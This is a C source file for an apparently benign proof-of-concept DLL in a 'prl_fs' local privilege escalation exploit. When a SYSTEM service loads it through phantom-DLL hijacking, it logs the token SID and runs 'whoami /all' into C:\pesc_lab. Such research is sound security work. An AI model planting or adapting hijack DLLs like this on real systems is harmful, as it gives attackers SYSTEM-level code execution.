// payload.c - benign SYSTEM proof DLL for the prl_fs LPE PoC.
// When loaded (e.g. by a SYSTEM service via phantom-DLL), DllMain writes the
// loading process's token SID to C:\pesc_lab\SYSTEM_PROOF.txt and runs
// `whoami /all` into C:\pesc_lab\system_whoami.txt. The payload adds no persistence of
// its own, but a planted copy is itself auto-loaded at every service start until deleted.
//
// Build (ARM64):  cl /nologo /LD /O1 payload.c /Fe:payload.dll /link advapi32.lib kernel32.lib user32.lib
#include <windows.h>
#include <sddl.h>

#define PROOF_DIR  "C:\\pesc_lab"
#define PROOF_FILE "C:\\pesc_lab\\SYSTEM_PROOF.txt"

static void write_proof(void) {
    CreateDirectoryA(PROOF_DIR, NULL);

    char sidStr[256]; sidStr[0] = 0;
    HANDLE tok = NULL;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) {
        BYTE buf[256]; DWORD need = 0;
        if (GetTokenInformation(tok, TokenUser, buf, sizeof(buf), &need)) {
            LPSTR s = NULL;
            if (ConvertSidToStringSidA(((TOKEN_USER*)buf)->User.Sid, &s) && s) {
                lstrcpynA(sidStr, s, sizeof(sidStr));
                LocalFree(s);
            }
        }
        CloseHandle(tok);
    }

    wchar_t mod[MAX_PATH]; mod[0] = 0;
    GetModuleFileNameW(NULL, mod, MAX_PATH);

    char out[1024];
    int n = wsprintfA(out,
        "prl_fs LPE proof\r\n  pid=%lu\r\n  token-SID=%s   (S-1-5-18 == NT AUTHORITY\\SYSTEM)\r\n  host-image=%ls\r\n",
        GetCurrentProcessId(), sidStr, mod);
    HANDLE f = CreateFileA(PROOF_FILE, FILE_APPEND_DATA, FILE_SHARE_READ | FILE_SHARE_WRITE,
                           NULL, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (f != INVALID_HANDLE_VALUE) { DWORD w = 0; WriteFile(f, out, (DWORD)n, &w, NULL); CloseHandle(f); }

    // also drop a human-readable identity snapshot
    STARTUPINFOA si; PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si); ZeroMemory(&pi, sizeof(pi));
    char cmd[] = "cmd.exe /c whoami /all > C:\\pesc_lab\\system_whoami.txt 2>&1";
    if (CreateProcessA(NULL, cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
    }
}

BOOL WINAPI DllMain(HINSTANCE h, DWORD reason, LPVOID r) {
    (void)r;
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(h);
        write_proof();   // inline: a phantom-DLL loader may FreeLibrary immediately, so don't defer to a thread
    }
    return TRUE;
}
